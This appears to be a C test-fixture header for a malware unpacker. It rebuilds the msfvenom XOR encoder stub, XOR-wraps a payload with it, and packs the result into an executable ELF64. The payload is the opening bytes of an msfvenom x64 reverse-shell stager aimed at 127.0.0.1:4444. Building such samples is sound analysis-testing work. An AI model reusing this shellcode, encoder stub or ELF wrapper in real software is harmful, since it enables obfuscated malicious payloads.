/*
 * msf_xor_fixture.h - the msfvenom XOR wrapper built from bytes: one layer (`wrap`) and the ELF64 that carries a layer at its entry
 * (`build_elf`). Shared by msf_xor.c (the module's own test) and unpack_chain.c (the UNPACK/DECRYPT chain), so the stub is spelled
 * once. Moved out of msf_xor.c unchanged (fix_pipe, 2026-12-06).
 */
#ifndef KOF_TESTS_MSF_XOR_FIXTURE_H
#define KOF_TESTS_MSF_XOR_FIXTURE_H

#include <stdint.h>
#include <string.h>

/* The payload every layer eventually reveals: the opening of the msfvenom x64
 * stager, which is what the measured samples decrypt to. */
static const uint8_t payload[] = {
	0x31,0xff,0x6a,0x09,0x58,0x99,0xb6,0x10,0x48,0x89,0xd6,0x4d,0x31,0xc9,
	0x6a,0x22,0x41,0x5a,0x6a,0x07,0x5a,0x0f,0x05,0x48,0x85,0xc0,0x78,0x51,
	0x6a,0x0a,0x41,0x59,0x50,0x6a,0x29,0x58,0x99,0x6a,0x02,0x5f,0x6a,0x01,
	0x5e,0x0f,0x05,0x48,0x85,0xc0,0x78,0x3b,0x48,0x97,0x48,0xb9,0x02,0x00,
	0x11,0x5c,0x7f,0x00,0x00,0x01,0x51,0x48,0x89,0xe6,0x6a,0x10,0x5a,0x6a,
	0x2a,0x58,0x0f,0x05,0x59,0x48,0x85,0xc0,0x79,0x25,0x49,0xff,0xc9,0x74,
	0x18,0x57,0x6a,0x23,0x58,0x6a,0x00,0x6a,0x05,0x48,0x89,0xde,0x48,0xf7
};

#define STUB_LEN 46u

/* The header the module reconstructs: ELF64 header plus one program header. */
#define ELF_HDR_N 0x78u

/*
 * Wrap `n` bytes at `in` in one layer, into `out`. Returns the wrapped length.
 *
 * The layout is the module's own listing read backwards: the fixed stub with
 * this layer's terminator patched into its two places, then the key, the
 * terminator, the ciphertext, and the marker.
 */
static inline uint64_t wrap(uint8_t *out, const uint8_t *in, uint64_t n,
		     uint8_t term, uint8_t m0, uint8_t m1,
		     const uint8_t *key, uint32_t keylen)
{
	static const uint8_t stub[STUB_LEN] = {
		0xeb,0x27,
		0x5b,0x53,0x5f,
		0xb0,0x00,                     /* [6]  = term          */
		0xfc,
		0xae,0x75,0xfd,
		0x57,0x59,
		0x53,0x5e,
		0x8a,0x06,
		0x30,0x07,
		0x48,0xff,0xc7,
		0x48,0xff,0xc6,
		0x66,0x81,0x3f,0x00,0x00,      /* [28],[29] = marker   */
		0x74,0x07,
		0x80,0x3e,0x00,                /* [34] = term          */
		0x75,0xea,
		0xeb,0xe6,
		0xff,0xe1,
		0xe8,0xd4,0xff,0xff,0xff
	};
	uint64_t at = 0, i;

	memcpy(out, stub, STUB_LEN);
	out[6]  = term;
	out[28] = m0;
	out[29] = m1;
	out[34] = term;
	at = STUB_LEN;
	memcpy(out + at, key, keylen);
	at += keylen;
	out[at++] = term;
	for (i = 0; i < n; i++)
		out[at + i] = (uint8_t)(in[i] ^ key[i % keylen]);
	at += n;
	out[at++] = m0;
	out[at++] = m1;
	return at;
}

/* An ELF64 with one executable PT_LOAD covering the file, entry at `body`. */
static inline uint64_t build_elf(uint8_t *f, const uint8_t *body, uint64_t n)
{
	const uint64_t base = 0x400000, off = 0x78;   /* msfvenom's own layout */
	uint64_t len = off + n;
	uint8_t *ph = f + 64;
	unsigned i;

	memset(f, 0, (size_t)len);
	memcpy(f, "\177ELF\2\1\1", 7);
	f[0x10] = 2;                                  /* ET_EXEC   */
	f[0x12] = 0x3e;                               /* EM_X86_64 */
	f[0x14] = 1;
	for (i = 0; i < 8; i++)
		f[0x18 + i] = (uint8_t)((base + off) >> (i * 8));
	f[0x20] = 64;                                 /* e_phoff   */
	f[0x34] = 64;                                 /* ehsize    */
	f[0x36] = 56;                                 /* phentsize */
	f[0x38] = 1;                                  /* phnum     */
	ph[0] = 1;                                    /* PT_LOAD   */
	ph[4] = 5;                                    /* R|X       */
	for (i = 0; i < 8; i++) {
		ph[0x10 + i] = (uint8_t)(base >> (i * 8));
		ph[0x18 + i] = (uint8_t)(base >> (i * 8));
		ph[0x20 + i] = (uint8_t)(len >> (i * 8));
		ph[0x28 + i] = (uint8_t)(len >> (i * 8));
	}
	ph[0x30] = 0x10;                              /* align 0x1000 */
	memcpy(f + off, body, (size_t)n);
	return len;
}

#endif /* KOF_TESTS_MSF_XOR_FIXTURE_H */
